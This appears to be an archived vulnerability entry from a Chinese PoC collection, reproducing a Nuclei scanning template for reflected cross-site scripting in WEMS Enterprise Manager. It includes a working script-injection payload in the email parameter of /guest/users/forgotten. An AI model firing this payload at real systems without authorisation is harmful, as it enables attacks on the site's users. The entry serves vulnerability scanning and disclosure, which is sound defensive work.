---
title: 'wems-manager-xss: WEMS Enterprise Manager - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WEMS Enterprise Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wems-manager-xss.yaml
biupoc_url: https://poc.biu.life/ti/VAkSRIJK4owlDDoP8A84L8rmpLV3b7fbAa-0QjlVucD48xASJBBAHhzF46dnskdjxceJrZBQFTKyb1hYjzRHMg8sUxRCqcYEgv7Mnm49s8s257Xw
references:
- https://cxsecurity.com/issue/WLB-2020010032
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2019-5551.php
- https://s4e.io/tools/wems-enterprise-manager-cross-site-scripting
- https://cve.imfht.com/detail/CVE-2020-21993?lang=en
---

# wems-manager-xss: WEMS Enterprise Manager - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VAkSRIJK4owlDDoP8A84L8rmpLV3b7fbAa-0QjlVucD48xASJBBAHhzF46dnskdjxceJrZBQFTKyb1hYjzRHMg8sUxRCqcYEgv7Mnm49s8s257Xw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WEMS Enterprise Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WEMS Enterprise Manager contains a cross-site scripting vulnerability via the /guest/users/forgotten endpoint and the email parameter, which allows a remote attacker to inject arbitrary JavaScript into the response return by the server.

## PoC

```yaml
id: wems-manager-xss

info:
  name: WEMS Enterprise Manager - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: WEMS Enterprise Manager contains a cross-site scripting vulnerability via the /guest/users/forgotten endpoint and the email parameter, which allows a remote attacker to inject arbitrary JavaScript into the response return by the server.
  reference:
    - https://packetstormsecurity.com/files/155777/WEMS-Enterprise-Manager-2.58-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: xss,packetstorm,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/guest/users/forgotten?email=%22%3E%3Cscript%3Econfirm(document.domain)%3C/script%3E'

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"><script>confirm(document.domain)</script>'
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 490a0046304402201923075c821d0245624ed8d3fafa97ab5c155ffa98b8970010a4cd8e3a35872e0220666753e383302dcd2f410b950b919b7faf41a7c83f691fa2836756d032ef21c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wems-manager-xss-wems-enterprise-manager-cross-site-scripting.yaml`](../../pocs/2025/2025_wems-manager-xss-wems-enterprise-manager-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wems-manager-xss.yaml
- https://cxsecurity.com/issue/WLB-2020010032
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2019-5551.php
- https://s4e.io/tools/wems-enterprise-manager-cross-site-scripting
- https://cve.imfht.com/detail/CVE-2020-21993?lang=en
